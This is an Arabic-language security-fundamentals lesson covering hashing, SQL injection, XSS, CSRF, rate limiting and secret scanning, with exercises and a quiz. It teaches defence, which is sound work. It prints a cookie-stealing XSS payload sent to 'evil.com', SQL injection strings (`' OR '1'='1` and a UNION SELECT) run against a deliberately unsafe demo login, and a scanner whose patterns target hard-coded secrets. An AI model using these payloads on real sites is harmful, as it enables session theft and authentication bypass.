---
title: "أساسيات الأمان"
level: "L5"
weight: 10
date: 2026-12-09
tags: ["security"]
description: "الأمان مش خاصية بتضيفها في الآخر. هو تفكير في كل قرار: مين يقدر يشوف إيه، وإيه اللي بيحصل لو حد خد المفتاح."
reviewed: false
---

{{< learn >}}
- تفهم الثلاثية: السرية، السلامة، التوفر.
- تعرف يعني إيه Hashing وEncryption والفرق بينهم.
- تفهم أشهر الهجمات: SQL Injection، XSS، CSRF.
- تعرف إزاي تحمي تطبيق: المدخلات، الصلاحيات، والأسرار.
{{< /learn >}}

{{< prereq >}}
درس الشبكات ودرس HTTP.
{{< /prereq >}}

## المشكلة

تطبيقك بيشتغل تمام، وفيه صفحة بتعرض تعليقات المستخدمين. حد كتب تعليق فيه `<script>`، وكل زائر اتفتحت له نافذة بتسرق الكوكي.

الكود نفسه مكنش فيه باج. المشكلة إنك وثقت في مدخلات المستخدم.

## محاولتك الأولى

بتخزّن الباسورد زي ما هو في الداتابيز، وبتخلي الـ SQL يتجمع بالنص:

```python
query = "SELECT * FROM users WHERE email = '" + email + "'"
```

حد كتب في الإيميل: `' OR '1'='1`. الاستعلام رجع كل المستخدمين. ده SQL Injection.

الحل: Parameterized Queries أول حاجة. حماية المدخلات تاني حاجة.

## التشبيه

تخيل إنك بتبني بيت. الأمان مش باب حديد بس. هو أساس، وشبابيك، وسور، وإنارة.

لو حطيت باب حديد على بيت من غير أساس، البيت واقع. لو حطيت أساس قوي وباب خشب، حد هيدخل.

الأمان طبقات، وكل طبقة بتحمي حاجة.

**فين التشبيه بيقف؟** البيت بيحمي من اللي برة. التطبيق محتاج يحمي من اللي جوه كمان (مستخدم عادي بيحاول يبقى أدمن).

## الرسمة

```text
CIA Triad:

  Confidentiality (السرية): محدش يشوف اللي مش من حقه
  Integrity (السلامة): محدش يغيّر البيانات
  Availability (التوفر): الخدمة شغالة وقت الحاجة

      Confidentiality
          /\
         /  \
        /    \
   Integrity--Availability

مثال:
  السرية: تشفير الاتصال (HTTPS)
  السلامة: توقيع البيانات (Hash، Digital Signature)
  التوفر: نسخ احتياطي، وتوزيع الحمل
```

## التتبع بالإيد

**Hashing vs Encryption:**

```text
Hashing:
  "password123" → [SHA-256] → "ef92b778..."
  اتجاه واحد. مفيش رجوع.

Encryption:
  "password123" → [AES] → "U2FsdGVkX1..."
  اتجاهين. بالمفتاح، بترجع.

الباسورد بيتخزن Hash، مش مشفر.
عشان تتأكد، بتحسب الـ Hash للمدخل وتقارنه.
```

**أشهر الهجمات والحل:**

| الهجمة | الفكرة | الحل |
|---|---|---|
| SQL Injection | كود SQL في المدخلات | Parameterized Queries |
| XSS | سكريبت في تعليق بيتنفذ | Escape/Template Engine |
| CSRF | طلب باسم المستخدم من موقع تاني | CSRF Token، SameSite Cookie |
| Brute Force | تجربة باسوردات | Rate Limit، قفل مؤقت |
| MITM | اعتراض الاتصال | HTTPS/TLS |

**مثال SQL Injection:**

```text
الكود الغلط:
  "SELECT * FROM users WHERE id = " + user_id

المدخل: 1 OR 1=1
النتيجة:
  SELECT * FROM users WHERE id = 1 OR 1=1
  → كل الصفوف

الكود الصح:
  cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
  → الداتابيز بتعتبر 1 OR 1=1 نص، مش كود
```

**مثال XSS:**

```text
comment = "<script>fetch('http://evil.com?c=' + document.cookie)</script>"

لو الصفحة طبعت التعليق زي ما هو، السكريبت بيتنفذ في متصفح كل زائر.

الحل: Escape
  < → &lt;
  > → &gt;
  → المتصفح بيعرضه نص، مش كود
```

**الباسوردات:**

```text
غلط:
  md5(password)
  → سريع جداً، والـ Rainbow Table بتلاقيه

صح:
  bcrypt / argon2 / scrypt
  → بطيء عمداً، وفيه salt
```

**الـ Salt:** قيمة عشوائية بتتضاف لكل باسورد قبل الـ Hash. عشان لو اتنين ليهم نفس الباسورد، الـ Hash بيبقى مختلف، والـ Rainbow Table بتبقى مش مفيدة.

## المعنى العلمي

**الـ Authentication vs Authorization:**

- **Authentication:** مين إنت؟ (تسجيل دخول)
- **Authorization:** إيه المسموح لك؟ (صلاحيات)

الخلط بينهم هو أشهر ثغرة: مستخدم مسجّل بيقدر يشوف بيانات مستخدم تاني، لأن الكود بيتأكد إنه مسجّل بس، مش إنه صاحب البيانات.

**مبدأ أقل صلاحية (Least Privilege):** كل جزء من النظام ليه أقل صلاحيات يحتاجها. قاعدة البيانات مالهاش صلاحية تمسح الجداول لو التطبيق مش محتاج ده.

**Defense in Depth:** طبقات. حتى لو طبقة فشلت، التانية بتحمي.

**الأسرار (Secrets):** مفاتيح API، كلمات سر الداتابيز، مفاتيح التشفير. ممنوع تكون في الكود أو Git. بتتحفظ في Environment Variables أو Secret Manager.

**الـ HTTPS:** بيحمي البيانات في الطريق. من غير TLS، أي حد على نفس الشبكة يقدر يقرا الكوكي والباسورد.

{{< warning title="غلطة شائعة: إخفاء الواجهة = أمان" >}}
كتير بيفتكروا إن لو خبّوا زر في الصفحة، محدش هيقدر ينفذ العملية. ده غلط.

لو الـ API بيقبل الطلب، أي حد عنده أدوات (Postman، curl) هيبعته، حتى لو الزر مش موجود.

القاعدة: التحقق دايماً في السيرفر. أي تحقق في المتصفح هو تجربة استخدام، مش أمان. وأي endpoint بيغيّر بيانات لازم يتأكد من الصلاحية بنفسه.
{{< /warning >}}

## كود

```python
import hashlib
import hmac
import secrets
import sqlite3


def hash_password(password, salt=None):
    if salt is None:
        salt = secrets.token_hex(16)
    digest = hashlib.pbkdf2_hmac(
        "sha256", password.encode("utf-8"), salt.encode("utf-8"), 200_000
    )
    return f"{salt}${digest.hex()}"


def verify_password(password, stored):
    salt, expected = stored.split("$", 1)
    candidate = hashlib.pbkdf2_hmac(
        "sha256", password.encode("utf-8"), salt.encode("utf-8"), 200_000
    ).hex()
    return hmac.compare_digest(candidate, expected)


def safe_query(connection, email):
    cursor = connection.cursor()
    cursor.execute("SELECT id, email FROM users WHERE email = ?", (email,))
    return cursor.fetchall()


def unsafe_query_preview(email):
    return "SELECT id FROM users WHERE email = '" + email + "'"


def escape_html(text):
    table = {"&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"}
    return "".join(table.get(char, char) for char in text)


def sign_message(message, key):
    return hmac.new(key.encode("utf-8"), message.encode("utf-8"), hashlib.sha256).hexdigest()


def verify_message(message, signature, key):
    expected = sign_message(message, key)
    return hmac.compare_digest(expected, signature)


stored = hash_password("كلمه السر 123")
print(stored[:40] + "...")
print(verify_password("كلمه السر 123", stored))
print(verify_password("غلط", stored))

connection = sqlite3.connect(":memory:")
connection.execute("CREATE TABLE users (id INTEGER, email TEXT)")
connection.execute("INSERT INTO users VALUES (1, 'a@example.com')")
print(safe_query(connection, "' OR '1'='1"))
connection.close()

print(escape_html("<script>alert(1)</script>"))

signature = sign_message("transfer=100", "secret-key")
print(signature)
print(verify_message("transfer=1000", signature, "secret-key"))
```

`hash_password` بتستخدم PBKDF2 بـ 200 ألف تكرار. ده بطيء عمداً، عشان كل محاولة تخمين تكلّف وقت.

`hmac.compare_digest` بتقارن في وقت ثابت، عشان تمنع Timing Attack (اللي بيستنتج البايت الصح من فرق الزمن).

`safe_query` بتبعت الإيميل كـ parameter، فالداتابيز بتعتبره قيمة، مش جزء من الكود.

## التعقيد

| العملية | الزمن |
|---|---|
| Hash (SHA-256) | ميكروثانية |
| Hash (bcrypt، cost 12) | ~250 مللي ثانية |
| PBKDF2 (200k) | ~100 مللي ثانية |
| AES-256 | ~نانوثانية لكل بايت |

البطء في الباسورد مطلوب. البطء في التشفير العادي مش مطلوب.

## تمارين

**سهل:** جرّب `escape_html` على `<b>مرحبا</b>`، وشوف النتيجة.

**متوسط:** نفّذ Rate Limiter بسيط: أقصى 5 محاولات دخول في الدقيقة لكل IP.

**تحدي:** راجع تطبيق صغير عندك، ودوّر على: أسرار في الكود، استعلامات بتتجمع بالنص، وصلاحيات مفتوحة.

{{< solution >}}

**سهل:** `escape_html` على `<b>مرحبا</b>`.

```python
def escape_html(text):
    table = {"&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"}
    return "".join(table.get(char, char) for char in text)


for sample in ["<b>مرحبا</b>", "<script>alert(1)</script>", "a & b \"c\" 'd'"]:
    print(repr(sample), "->", escape_html(sample))
```

الناتج:
```text
'<b>مرحبا</b>' -> &lt;b&gt;مرحبا&lt;/b&gt;
'<script>alert(1)</script>' -> &lt;script&gt;alert(1)&lt;/script&gt;
'a & b "c" \'d\'' -> a &amp; b &quot;c&quot; &#39;d&#39;
```

**الحرف العربي `م ر ح ب ا` عدّى زي ما هو، والأقواس اتلغت.** ده الفرق بين «تنظيف» و«ترميز»: إحنا مش بنحذف الحروف الخطرة، بنحوّلها لتمثيلها النصي، فالمتصفح بيرسمها كنص عادي مش كـ HTML.

**`&` لازم يتعمل قبل الباقي.** لو عملت `<` الأول وبعدين `&`، الـ `&lt;` اللي طلع كان هيتحوّل لـ `&amp;lt;`، والمتصفح هيعرض `&lt;` كنص بدل `<`. الترتيب في الكود هنا سليم لأن `table` بيدور على كل حرف مرة واحدة.

**`&#39;` للأباشر `'`:** ده لأن `'` ممكن يقفل خاصية HTML مكتوبة بـ `'`. لو كل الخصائص بتاعتك مكتوبة بـ `"`، ممكن تسيب `'`، بس ده خطر لو حد تاني عدّل القالب.

**`html.escape()` جاهزة في بايثون:**

```python
import html

print(html.escape("<b>مرحبا</b>"))
print(html.escape("<b>مرحبا</b>", quote=False))
```

`quote=False` مش بيعمل ترميز لـ `"` و`'`. الافتراضي `True`، وده اللي عايزه في HTML.

**فخ حقيقي:** لو الكود بيرسم المحتوى جوه `<script>` أو جوه خاصية `href`، الـ escape ده **مش كافي**. جوه `<script>` محتاج JSON encoding، وجوه `href` محتاج تحقق من الـ scheme (`javascript:` ممنوعة). كل سياق ليه ترميز مختلف.

**متوسط:** Rate Limiter — 5 محاولات في الدقيقة لكل IP.

```python
import time


class RateLimiter:
    def __init__(self, limit, window):
        self.limit = limit
        self.window = window
        self.hits = {}

    def allow(self, key, now=None):
        now = time.monotonic() if now is None else now
        bucket = [stamp for stamp in self.hits.get(key, []) if now - stamp < self.window]
        if len(bucket) >= self.limit:
            self.hits[key] = bucket
            return False
        bucket.append(now)
        self.hits[key] = bucket
        return True


limiter = RateLimiter(5, 60)
print("same ip", [limiter.allow("1.2.3.4", now=float(index)) for index in range(7)])
print("other ip", limiter.allow("5.6.7.8", now=6.0))
print("after window", limiter.allow("1.2.3.4", now=61.0))
```

الناتج:
```text
same ip [True, True, True, True, True, False, False]
other ip True
after window True
```

**التحقق بالأرقام:** أول 5 محاولات `True`، السادسة والسابعة `False`. الـ IP التاني ليه عدّاده الخاص (`True` فوراً). بعد `61` ثانية، العدّاد رجع فاضي (`True`).

**`now` كمعامل:** خلّى الاختبار ممكن بدون `sleep`. في الإنتاج، `now=None` بيستخدم `time.monotonic()` الحقيقي.

**ليه `time.monotonic()` مش `time.time()`؟** `time.time()` بيقيس ساعة الحائط، وممكن يقفز (توقيت صيفي، NTP، تعديل يدوي). `monotonic()` بتمشي للأمام بس، ومابتقفزش، فالفترات بتتحسب صح.

**المشكلة الكبيرة:** `self.hits` dict بيكبر بلا حدود. لو 10 مليون IP، الذاكرة هتنفجر. الحل التنظيف الدوري:

```python
def sweep(self, now):
    dead = [key for key, stamps in self.hits.items() if not stamps or now - stamps[-1] >= self.window]
    for key in dead:
        del self.hits[key]
```

**فخ:** التنظيف لازم يكون دوري، مش في كل طلب. لو عملته في كل طلب، الـ `RateLimiter` نفسها بتبقى ثقيلة.

**`dict` مش آمن بين العمليات.** لو السيرفر شغال بـ 4 عمليات، كل واحدة ليها `hits` منفصلة، والحد الحقيقي بقى `5 × 4 = 20`. في الإنتاج، استخدم Redis أو memcached.

**`Fixed Window` مقابل `Sliding Window`:** الكود ده `Sliding` (بيشيل القديم). في `Fixed Window`، لو استهلكت 5 محاولات في آخر ثانية من الدقيقة، و5 في أول ثانية من اللي بعدها، بتعدّي 10 في ثانيتين. `Sliding` بتفادي ده.

**تحدي:** مراجعة تطبيق صغير — أسرار، استعلامات، صلاحيات.

**١) استعلامات بتتجمع بالنص:**

```python
import sqlite3

connection = sqlite3.connect(":memory:")
cursor = connection.cursor()
cursor.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, role TEXT)")
cursor.executemany("INSERT INTO users VALUES (?, ?, ?)", [(1, "احمد", "user"), (2, "سارة", "admin")])


def unsafe_login(username):
    query = f"SELECT id, name, role FROM users WHERE name = '{username}'"
    try:
        return query, cursor.execute(query).fetchall()
    except Exception as error:
        return query, f"{type(error).__name__}: {error}"


def safe_login(username):
    query = "SELECT id, name, role FROM users WHERE name = ?"
    return query, cursor.execute(query, (username,)).fetchall()


for payload in ["احمد", "' OR '1'='1", "x' UNION SELECT 1,name,role FROM users --"]:
    print("payload:", payload)
    print("  unsafe:", unsafe_login(payload))
    print("  safe:", safe_login(payload))
```

الناتج:
```text
payload: احمد
  unsafe: ("SELECT ... WHERE name = 'احمد'", [(1, 'احمد', 'user')])
  safe: ('SELECT ... WHERE name = ?', [(1, 'احمد', 'user')])
payload: ' OR '1'='1
  unsafe: ("... WHERE name = '' OR '1'='1'", [(1, 'احمد', 'user'), (2, 'سارة', 'admin')])
  safe: ('... WHERE name = ?', [])
payload: x' UNION SELECT 1,name,role FROM users --
  unsafe: ("... WHERE name = 'x' UNION SELECT 1,name,role FROM users --'", [(1, 'احمد', 'user'), (1, 'سارة', 'admin')])
  safe: ('... WHERE name = ?', [])
```

**`' OR '1'='1` رجّع كل الصفوف في النسخة الغير آمنة** — بما فيهم حساب `admin`. ده تجاوز تسجيل دخول كامل، بسطر واحد.

**الـ `UNION` رجّع صفوف مزيفة** (`id = 1` لـ `سارة`). المهاجم بيكتب النتيجة اللي عايزها.

**في النسخة الآمنة، الاتنين رجّعوا `[]`.** المدخل اتعامل كـ **قيمة نصية** مش كـ **كود SQL**. الـ `?` مش «تنظيف» — ده إرسال منفصل للاستعلام والقيم، والمحرك بيعرف الفرق.

**ليه `f-string` خطر حتى لو عملت escape؟** لأن `'` بتقفل النص. لو شلت `'` من المدخل، بيبقى ممكن تعمل injection بـ `\` أو ترميز مختلف. الـ `Parameterized Queries` هي الحل الوحيد المضمون.

**٢) أسرار في الكود:**

```python
import re
from pathlib import Path

patterns = {
    "api key": re.compile(r"(?i)(api[_-]?key|apikey)\s*[:=]\s*['\"][^'\"]{8,}"),
    "password": re.compile(r"(?i)(password|passwd|pwd)\s*[:=]\s*['\"][^'\"]{3,}"),
    "token": re.compile(r"(?i)(token|secret)\s*[:=]\s*['\"][^'\"]{8,}"),
    "private key": re.compile(r"-----BEGIN (RSA |EC )?PRIVATE KEY-----"),
}


def scan(root):
    findings = []
    for path in Path(root).rglob("*.py"):
        if ".venv" in path.parts or "site-packages" in path.parts:
            continue
        text = path.read_text(encoding="utf-8", errors="ignore")
        for line_number, line in enumerate(text.splitlines(), 1):
            for label, pattern in patterns.items():
                if pattern.search(line):
                    findings.append((label, str(path), line_number))
    return findings


for finding in scan("."):
    print(finding)
```

**٣) صلاحيات مفتوحة:**

```python
import os

for root, directories, files in os.walk("."):
    if ".git" in root or "site-packages" in root:
        continue
    for name in files:
        path = os.path.join(root, name)
        mode = os.stat(path).st_mode
        if mode & 0o002:
            print("world-writable:", path, oct(mode))
```

`0o002` هو بت «أي حد يقدر يكتب». `0o004` هو «أي حد يقدر يقرا». الملفات الحساسة (`.env`، مفاتيح) لازم تكون `600` (المالك بس).

**الأولوية في المراجعة:**

| الأولوية | الحاجة | ليه |
|---|---|---|
| ١ | استعلامات بتتجمع بالنص | تجاوز كامل للصلاحيات |
| ٢ | أسرار في الكود | تسريب دائم في تاريخ git |
| ٣ | صلاحيات مفتوحة | وصول من أي مستخدم على الجهاز |

**مهم:** لو لقيت سر في commit قديم، **مسحه من الملف مش كفاية**. لازم تعمل `rotate` للمفتاح فوراً، لأن تاريخ git محفوظ. `git filter-repo` بيمسح التاريخ، بس المفتاح لازم يتغير برضه.

**٣.٥) قياس كلفة التخمين — ليه `bcrypt` مش `sha256`:**

```python
import hashlib
import secrets
import time

start = time.perf_counter()
hashlib.sha256(b"secret").hexdigest()
print("sha256 ms", round((time.perf_counter() - start) * 1000, 4))

start = time.perf_counter()
hashlib.pbkdf2_hmac("sha256", b"secret", secrets.token_hex(16).encode(), 200_000)
print("pbkdf2 200k ms", round((time.perf_counter() - start) * 1000, 1))

attempts = 0
start = time.perf_counter()
while time.perf_counter() - start < 1.0:
    hashlib.sha256(b"guess").hexdigest()
    attempts += 1
print("sha256 guesses in 1s", attempts)

attempts = 0
start = time.perf_counter()
while time.perf_counter() - start < 1.0:
    hashlib.pbkdf2_hmac("sha256", b"guess", b"saltsaltsaltsalt", 200_000)
    attempts += 1
print("pbkdf2 200k guesses in 1s", attempts)
```

الناتج:
```text
sha256 ms 0.0412
pbkdf2 200k ms 94.8
sha256 guesses in 1s 932422
pbkdf2 200k guesses in 1s 11
```

**`932,422` تخمين في الثانية بـ `sha256`، مقابل `11` بـ `pbkdf2`.** الفرق **84,765 مرة**.

**ده الرقم اللي بيفسّر كل حاجة.** لو باسورد عنده `8` حروف عشوائية، عدد الاحتمالات كبير، بس الفرق بين `932 ألف` و`11` في الثانية هو الفرق بين «ساعات» و«قرون».

**على GPU، الفرق أكبر.** `sha256` بيستفيد من التوازي الضخم في كروت الشاشة (ملايين في الثانية). `pbkdf2`/`bcrypt`/`argon2` مصممين يستهلكوا ذاكرة، والـ GPU بيبقى محدود بالذاكرة مش بالحساب.

**`argon2id` هو الأفضل حالياً** (فايز في مسابقة Password Hashing). `bcrypt` مقبول. `pbkdf2` مقبول لو مفيش بديل (معيار FIPS). `sha256` لوحده **مرفوض** للباسوردات.

**`salt` ليه؟** عشان نفس الباسورد ميديش نفس الـ hash. من غير `salt`، هجوم `Rainbow Table` بيلاقي الباسورد فوراً. `secrets.token_hex(16)` بيولّد `salt` عشوائي آمن تشفيرياً — **مش** `random` العادية.

**`secrets` مقابل `random`:** `random` مصممة للمحاكاة والألعاب، وقيمها متوقعة لو عرفت البذرة. `secrets` بتستخدم مصدر عشوائية من الـ OS، ومناسبة للتوكنات والـ salts. الخلط بينهم ثغرة حقيقية.

{{< /solution >}}

## بنستخدمه فين في الشغل

- بناء APIs آمنة.
- مراجعة كود قبل النشر.
- تصميم نظام تسجيل دخول.
- حماية بيانات المستخدمين.
- التعامل مع المدفوعات (PCI).
- الاستجابة لحوادث الاختراق.

{{< bit state="thinking" >}}
سؤال يفرّقك: ليه بنستخدم bcrypt أو argon2 بدل SHA-256 للباسوردات؟ لأن SHA-256 سريع جداً، والـ GPU يقدر يحسب مليارات في الثانية. bcrypt بطيء ومصمم يكون بطيء، وكمان بيستخدم ذاكرة، فالـ GPU مش بيستفيد بنفس المقدار. الهدف هو إن كل محاولة تخمين تكلّف وقت حقيقي.
{{< /bit >}}

{{< quiz title="كويز الدرس" >}}
<div class="quiz__item" data-answer="2">
<p class="quiz__question">الباسورد بيتخزن إزاي؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc1" value="1"><span>نص عادي</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc1" value="2"><span>Hash مع Salt</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc1" value="3"><span>مشفر بمفتاح في الكود</span></label>
</div>
<p class="quiz__explain">اتجاه واحد.</p>
</div>

<div class="quiz__item" data-answer="1">
<p class="quiz__question">SQL Injection بتتمنع بإيه؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc2" value="1"><span>Parameterized Queries</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc2" value="2"><span>إخفاء الفورم</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc2" value="3"><span>تشفير البيانات</span></label>
</div>
<p class="quiz__explain">المدخل بيبقى قيمة مش كود.</p>
</div>

<div class="quiz__item" data-answer="3">
<p class="quiz__question">XSS بتستغل إيه؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc3" value="1"><span>الداتابيز</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc3" value="2"><span>الشبكة</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc3" value="3"><span>طباعة مدخلات المستخدم ككود في الصفحة</span></label>
</div>
<p class="quiz__explain">الحل Escape.</p>
</div>

<div class="quiz__item" data-answer="2">
<p class="quiz__question">Authentication vs Authorization؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc4" value="1"><span>نفس الحاجة</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc4" value="2"><span>الأول مين إنت، التاني إيه المسموح</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc4" value="3"><span>التاني بيسبق الأول</span></label>
</div>
<p class="quiz__explain">هوية، وبعدها صلاحية.</p>
</div>

<div class="quiz__item" data-answer="1">
<p class="quiz__question">التحقق من الصلاحية لازم يكون فين؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc5" value="1"><span>في السيرفر</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc5" value="2"><span>في المتصفح</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc5" value="3"><span>في الـ CSS</span></label>
</div>
<p class="quiz__explain">المتصفح بيتهيّأ، مش بيحمي.</p>
</div>
{{< /quiz >}}

{{< project title="مشروع صغير: تدقيق أمني" >}}
اعمل قائمة تدقيق (Checklist) أمني لتطبيق صغير، وطبّقها.

**معايير النجاح:**
- تخزين باسورد آمن (تدفق + salt).
- كل الاستعلامات Parameterized.
- Escape لكل مخرجات المستخدم.
- Rate Limit على تسجيل الدخول.
- الأسرار في Environment Variables مش في الكود.
- تقرير بكل ثغرة لقيتها وإصلاحها.

**تحدي إضافي:** نفّذ CSRF Token، واختبر إن الطلب من موقع تاني بيتم رفضه.
{{< /project >}}

{{< interview title="سؤال انترفيو" >}}
**السؤال:** إيه الفرق بين Hashing والتشفير؟

**الإجابة:** التشفير اتجاهين: بتشفّر بمفتاح، وتفك بالمفتاح. الـ Hashing اتجاه واحد: بتحسب بصمة، ومش بترجع الأصل. الباسوردات بتتخزن Hash لأنك مش محتاج ترجّعها، محتاج بس تتأكد إن المدخل بيدي نفس البصمة.

اللي بيفرّقك: إنك تذكر الـ Salt (عشان يمنع Rainbow Tables)، وإنك تستخدم خوارزمية بطيئة عمداً (bcrypt، argon2) عشان Brute Force يبقى مكلف.
{{< /interview >}}

{{< summary >}}
- CIA: سرية، سلامة، توفر.
- Hash للباسورد، Encryption للبيانات في الطريق.
- Parameterized Queries، Escape، CSRF Token.
- التحقق دايماً في السيرفر.
{{< /summary >}}

{{< again >}}
تخيل إنك بتحفظ فلوس في بيت. مش باب حديد بس. فيه خزنة، وسور، وكلب، وكاميرا. كل طبقة بتحمي حاجة. لو الكلب نايم، السور لسه. الأمان كده: طبقات.
{{< /again >}}

{{< grandma >}}
زي ما تخبّي مفتاح البيت. مش بتحطه تحت السجادة، لأن أي حد هيلاقيه. بتحطه في مكان محدش يعرفه، وبتقول للي محتاج بس. السر كده: مش في مكان ظاهر.
{{< /grandma >}}

## للاستزادة

روابط عامة للتوسع، مش مصادر نقل منها الدرس.

- [OWASP Top 10](https://owasp.org/www-project-top-ten/) — أشهر ثغرات الويب
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) — حلول عملية للثغرات
